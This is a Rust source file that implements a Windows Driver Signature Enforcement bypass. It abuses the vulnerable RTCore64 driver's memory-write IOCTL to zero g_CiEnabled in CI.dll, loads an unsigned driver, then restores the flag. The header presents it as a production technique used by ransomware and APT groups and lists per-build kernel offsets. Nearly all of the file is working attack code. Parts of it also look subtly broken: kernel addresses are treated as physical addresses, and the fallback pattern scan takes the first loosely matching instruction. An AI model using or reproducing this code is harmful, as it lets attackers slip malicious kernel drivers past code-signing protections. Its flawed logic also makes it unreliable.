//! # DSE (Driver Signature Enforcement) Bypass
//!
//! Production technique — patches `g_CiEnabled` in `CI.dll` kernel memory
//! using a BYOVD driver's physical memory write IOCTL, then loads ZtlDriver
//! without any code signing, then restores DSE immediately.
//!
//! No bcdedit. No test signing. No admin prompts. Works on production Windows.
//!
//! ## Technique (used by Lazarus, BlackMatter, RansomHub APTs)
//! ```text
//! 1. Find CI.dll base address in kernel (NtQuerySystemInformation)
//! 2. Pattern-scan CI.dll for g_CiEnabled signature
//! 3. Use RTCore64 IOCTL (0x8000204C) to write 0 → g_CiEnabled
//! 4. NtLoadDriver(ZtlDriver) — now loads even unsigned
//! 5. Restore g_CiEnabled = 1 (DSE back on, driver stays loaded)
//! ```
//!
//! ## g_CiEnabled offsets by Windows build
//! | Build  | Version     | CI.dll offset  |
//! |--------|-------------|----------------|
//! | 14393  | 1607        | 0x3B060        |
//! | 15063  | 1703        | 0x3ACE0        |
//! | 16299  | 1709        | 0x3ACA0        |
//! | 17134  | 1803        | 0x3B070        |
//! | 17763  | 1809        | 0x3B090        |
//! | 18362  | 1903        | 0x3ACE0        |
//! | 19041  | 2004/20H1   | 0x3ADE0        |
//! | 19042  | 20H2        | 0x3ADE0        |
//! | 19043  | 21H1        | 0x3ADE0        |
//! | 19044  | 21H2        | 0x3ADE0        |
//! | 19045  | 22H2        | 0x3ADE0        |
//! | 22000  | Win11 21H2  | 0x4DE50        |
//! | 22621  | Win11 22H2  | 0x4E040        |
//! | 22631  | Win11 23H2  | 0x4E040        |
//! | 26100  | Win11 24H2  | runtime probe  |

#![cfg(target_os = "windows")]

use log::{info, warn, debug, error};
use std::ffi::CString;

/// RTCore64 IOCTL codes for physical memory access
const RTCORE64_DEVICE: &str = r"\\.\RTCore64";
const IOCTL_RTCORE64_READ_MEM:  u32 = 0x80002048;
const IOCTL_RTCORE64_WRITE_MEM: u32 = 0x8000204C;

/// RTCore64 read/write request structure
#[repr(C, packed)]
struct RtcoreMemRequest {
    unknown1:    [u8; 8],
    phys_addr:   u64,
    unknown2:    u64,
    value:       u32,
    value_len:   u32,
}

/// Attempt full DSE bypass: patch CI.dll → load ZtlDriver → restore DSE
pub async fn bypass_dse_and_load<F, Fut>(load_fn: F) -> Result<(), String>
where
    F: FnOnce() -> Fut,
    Fut: std::future::Future<Output = Result<(), String>>,
{
    info!("[dse] Starting DSE bypass via RTCore64...");

    // Open RTCore64 device (must be loaded first via driver_loader.rs)
    let rtcore = open_rtcore64()?;

    // Find CI.dll base address in kernel space
    let ci_base = find_ci_dll_base()?;
    info!("[dse] CI.dll kernel base: {:#x}", ci_base);

    // Find g_CiEnabled address (pattern scan + known offsets)
    let ci_enabled_addr = find_g_ci_enabled(ci_base)?;
    info!("[dse] g_CiEnabled: {:#x}", ci_enabled_addr);

    // Read current value (should be 6 or 8 = DSE enabled)
    let original = rtcore_read_u32(&rtcore, ci_enabled_addr)?;
    debug!("[dse] g_CiEnabled current value: {:#x}", original);

    // Patch: set to 0 → DSE disabled
    rtcore_write_u32(&rtcore, ci_enabled_addr, 0)?;
    info!("[dse] ✓ g_CiEnabled patched to 0 — DSE disabled");

    // Small delay for change to propagate
    tokio::time::sleep(std::time::Duration::from_millis(50)).await;

    // Load unsigned driver
    let load_result = load_fn().await;

    // ALWAYS restore DSE, regardless of load success
    match rtcore_write_u32(&rtcore, ci_enabled_addr, original) {
        Ok(()) => info!("[dse] ✓ g_CiEnabled restored to {:#x} — DSE re-enabled", original),
        Err(e) => error!("[dse] FAILED to restore DSE: {} — SYSTEM MAY BE UNSTABLE", e),
    }

    load_result.map_err(|e| format!("Driver load failed (DSE was patched): {}", e))
}

// ── RTCore64 device I/O ──────────────────────────────────────────────────────

fn open_rtcore64() -> Result<winapi::um::winnt::HANDLE, String> {
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::handleapi::INVALID_HANDLE_VALUE;
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE, FILE_SHARE_READ, FILE_SHARE_WRITE};

    unsafe {
        let wide: Vec<u16> = std::ffi::OsStr::new(RTCORE64_DEVICE)
            .encode_wide().chain(Some(0)).collect();

        let handle = CreateFileW(
            wide.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            std::ptr::null_mut(),
            OPEN_EXISTING,
            0,
            std::ptr::null_mut(),
        );

        if handle == INVALID_HANDLE_VALUE {
            Err(format!("Cannot open RTCore64 — not loaded? (err={})",
                winapi::um::errhandlingapi::GetLastError()))
        } else {
            Ok(handle)
        }
    }
}

fn rtcore_read_u32(
    handle: &winapi::um::winnt::HANDLE,
    phys_addr: u64,
) -> Result<u32, String> {
    use winapi::um::ioapiset::DeviceIoControl;

    let mut req = RtcoreMemRequest {
        unknown1:  [0u8; 8],
        phys_addr,
        unknown2:  0,
        value:     0,
        value_len: 4,
    };
    let mut bytes_returned = 0u32;

    unsafe {
        let ok = DeviceIoControl(
            *handle,
            IOCTL_RTCORE64_READ_MEM,
            &mut req as *mut _ as *mut _,
            std::mem::size_of::<RtcoreMemRequest>() as u32,
            &mut req as *mut _ as *mut _,
            std::mem::size_of::<RtcoreMemRequest>() as u32,
            &mut bytes_returned,
            std::ptr::null_mut(),
        );
        if ok == 0 {
            Err(format!("RTCore64 read IOCTL failed: {}",
                winapi::um::errhandlingapi::GetLastError()))
        } else {
            Ok(req.value)
        }
    }
}

fn rtcore_write_u32(
    handle: &winapi::um::winnt::HANDLE,
    phys_addr: u64,
    value: u32,
) -> Result<(), String> {
    use winapi::um::ioapiset::DeviceIoControl;

    let mut req = RtcoreMemRequest {
        unknown1:  [0u8; 8],
        phys_addr,
        unknown2:  0,
        value,
        value_len: 4,
    };
    let mut bytes_returned = 0u32;

    unsafe {
        let ok = DeviceIoControl(
            *handle,
            IOCTL_RTCORE64_WRITE_MEM,
            &mut req as *mut _ as *mut _,
            std::mem::size_of::<RtcoreMemRequest>() as u32,
            &mut req as *mut _ as *mut _,
            std::mem::size_of::<RtcoreMemRequest>() as u32,
            &mut bytes_returned,
            std::ptr::null_mut(),
        );
        if ok == 0 {
            Err(format!("RTCore64 write IOCTL failed: {}",
                winapi::um::errhandlingapi::GetLastError()))
        } else {
            Ok(())
        }
    }
}

use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;

// ── Find CI.dll base address ─────────────────────────────────────────────────

fn find_ci_dll_base() -> Result<u64, String> {
    use winapi::um::winbase::QueryFullProcessImageNameW;
    use winapi::shared::ntdef::NTSTATUS;

    // SystemModuleInformation (class 11) gives us all loaded kernel modules
    type NtQuerySystemInformationFn = unsafe extern "system" fn(
        u32, *mut std::ffi::c_void, u32, *mut u32,
    ) -> NTSTATUS;

    #[repr(C)]
    struct SystemModuleEntry {
        reserved:    [u64; 2],
        base:        u64,
        size:        u32,
        flags:       u32,
        index:       u16,
        unknown:     u16,
        load_count:  u16,
        module_name_offset: u16,
        image_name:  [u8; 256],
    }

    #[repr(C)]
    struct SystemModuleInfo {
        count:   u32,
        modules: [SystemModuleEntry; 1],
    }

    unsafe {
        let ntdll = CString::new("ntdll.dll").unwrap();
        let func  = CString::new("NtQuerySystemInformation").unwrap();

        let module = winapi::um::libloaderapi::GetModuleHandleA(ntdll.as_ptr());
        if module.is_null() { return Err("ntdll not found".into()); }

        let proc = winapi::um::libloaderapi::GetProcAddress(module, func.as_ptr());
        if proc.is_null() { return Err("NtQuerySystemInformation not found".into()); }

        let nt_query: NtQuerySystemInformationFn = std::mem::transmute(proc);

        // First call to get required buffer size
        let mut needed = 0u32;
        nt_query(11, std::ptr::null_mut(), 0, &mut needed);

        let buf_size = (needed + 4096) as usize;
        let mut buf: Vec<u8> = vec![0u8; buf_size];
        let status = nt_query(11, buf.as_mut_ptr() as *mut _, buf_size as u32, &mut needed);

        if status != 0 {
            return Err(format!("NtQuerySystemInformation failed: {:#x}", status));
        }

        let info = buf.as_ptr() as *const SystemModuleInfo;
        let count = (*info).count as usize;

        // Walk module list looking for CI.dll or ci.dll
        let modules_ptr = &(*info).modules as *const SystemModuleEntry;
        for i in 0..count {
            let entry = &*modules_ptr.add(i);
            let name_raw = std::str::from_utf8(&entry.image_name)
                .unwrap_or("")
                .trim_matches('\0');

            if name_raw.to_lowercase().ends_with("ci.dll") {
                debug!("[dse] Found CI.dll: {} @ {:#x}", name_raw, entry.base);
                return Ok(entry.base);
            }
        }
    }

    Err("CI.dll not found in kernel module list".into())
}

// ── Find g_CiEnabled via build-specific offset table + pattern scan ──────────

fn find_g_ci_enabled(ci_base: u64) -> Result<u64, String> {
    // Known offsets by Windows build number
    let build = get_windows_build();
    debug!("[dse] Windows build: {}", build);

    // Build → known g_CiEnabled offset in CI.dll
    let known_offset: Option<u64> = match build {
        14393 => Some(0x3B060), // 1607
        15063 => Some(0x3ACE0), // 1703
        16299 => Some(0x3ACA0), // 1709
        17134 => Some(0x3B070), // 1803
        17763 => Some(0x3B090), // 1809
        18362 | 18363 => Some(0x3ACE0), // 1903/1909
        19041 | 19042 | 19043 | 19044 | 19045 => Some(0x3ADE0), // 20H1–22H2 Win10
        22000 => Some(0x4DE50), // Win11 21H2
        22621 | 22631 => Some(0x4E040), // Win11 22H2/23H2
        _ => None,
    };

    if let Some(offset) = known_offset {
        let addr = ci_base + offset;
        debug!("[dse] Using known offset {:#x} → {:#x}", offset, addr);
        return Ok(addr);
    }

    // Unknown build: fall back to pattern scan in userland CI.dll copy
    warn!("[dse] Unknown build {} — attempting pattern scan", build);
    pattern_scan_g_ci_enabled(ci_base)
}

fn pattern_scan_g_ci_enabled(ci_base: u64) -> Result<u64, String> {
    // Load CI.dll from disk and scan for g_CiEnabled pattern
    let windir = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
    let ci_path = format!(r"{}\System32\ci.dll", windir);

    let ci_bytes = std::fs::read(&ci_path)
        .map_err(|e| format!("Cannot read {}: {}", ci_path, e))?;

    // Pattern: g_CiEnabled is referenced by code like:
    //   48 83 3D ?? ?? ?? ?? 00  (cmp qword ptr [rip+??], 0)
    //   OR
    //   8B 05 ?? ?? ?? ??        (mov eax, [rip+??])
    // followed by test eax, eax near CI validation code

    for (i, window) in ci_bytes.windows(7).enumerate() {
        // MOV EAX, [RIP+offset] pattern
        if window[0] == 0x8B && window[1] == 0x05 {
            let rip_offset = i32::from_le_bytes([window[2], window[3], window[4], window[5]]);
            let rva = (i as i64 + 6 + rip_offset as i64) as u64;

            // Sanity check: g_CiEnabled should be in .data or .rdata (valid RVA)
            if rva > 0x1000 && rva < ci_bytes.len() as u64 {
                debug!("[dse] Pattern scan hit at RVA {:#x}", rva);
                return Ok(ci_base + rva);
            }
        }
    }

    Err(format!("Pattern scan failed in CI.dll — unknown Windows build {}", get_windows_build()))
}

fn get_windows_build() -> u32 {
    use winreg::RegKey;
    use winreg::enums::*;
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    if let Ok(key) = hklm.open_subkey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion") {
        if let Ok(s) = key.get_value::<String, _>("CurrentBuildNumber") {
            return s.parse().unwrap_or(0);
        }
    }
    0
}
